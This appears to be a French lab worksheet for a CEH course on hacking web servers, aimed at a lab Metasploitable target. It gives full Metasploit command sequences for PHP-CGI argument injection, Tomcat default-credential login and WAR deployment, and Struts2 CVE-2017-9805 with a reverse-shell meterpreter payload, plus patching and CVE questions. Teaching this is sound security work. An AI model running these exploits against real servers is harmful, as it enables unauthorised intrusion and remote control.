# Jour 13 : Hacking Web Servers

**Durée** : 2h30 · **Niveau** : Intermédiaire · **Module CEH 13**

## Objectifs
- Appliquer le Module 13 (`13.Hacking webservers.pdf`) et les 3 TP associés (`Chapter 13 - Practical 1/2/3.txt`).
- Exploiter trois vulnérabilités réelles de serveurs web sur Metasploitable (PHP-CGI, Tomcat, Struts2) via Metasploit.
- Relier chaque exploitation à sa CVE et à son correctif.

## Environnement
Kali (Metasploit) → Metasploitable 2 du lab uniquement.

## Étapes
1. **PHP-CGI argument injection** (Practical 1) :
   ```bash
   sudo msfconsole
   search php cgi
   use exploit/multi/http/php_cgi_arg_injection
   show options
   set RHOSTS <IP_Metasploitable>
   exploit
   ```
   Une fois le shell obtenu : `id`, `whoami`, puis `background`.
2. **Tomcat manager, identifiants par défaut** (Practical 2) :
   ```bash
   search tomcat
   use auxiliary/scanner/http/tomcat_mgr_login
   set RHOSTS <IP_Metasploitable>
   set RPORT 8180
   run
   back
   use exploit/multi/http/tomcat_mgr_deploy
   set RHOSTS <IP_Metasploitable>
   set RPORT 8180
   set HttpUsername tomcat
   set HttpPassword tomcat
   exploit
   ```
3. **Struts2 REST / XStream (CVE-2017-9805)** (Practical 3, si ta cible dispose d'une app Struts vulnérable de lab) :
   ```bash
   search CVE-2017-9805
   use exploit/multi/http/struts2_rest_xstream
   set TARGETURI /orders/3
   set RHOSTS <IP_cible>
   show targets
   set TARGET 4
   set payload linux/x86/meterpreter/reverse_tcp
   exploit
   ```
4. Pour chaque exploitation réussie : recherche la CVE sur `cvedetails.com`, note le score CVSS et la version corrigée.
5. **Durcissement** : sur une VM de test, applique le correctif ou désactive le service vulnérable, puis relance l'exploit pour vérifier qu'il échoue.

## Questions
1. Pourquoi des identifiants par défaut (Tomcat) restent-ils un problème si fréquent en entreprise ?
2. Qu'est-ce qui rend une vulnérabilité de désérialisation (Struts2/XStream) particulièrement dangereuse ?
3. Quelle est la différence entre une exploitation côté serveur et côté client ?

## Livrable (rapport)
- Pour chaque TP réussi : commande Metasploit, capture de l'accès obtenu, CVE et correctif.
- Tableau récapitulatif : service / vulnérabilité / CVE / CVSS / correctif.
- Preuve qu'un correctif (ou la désactivation du service) bloque l'exploit.
- Réponses aux 3 questions.
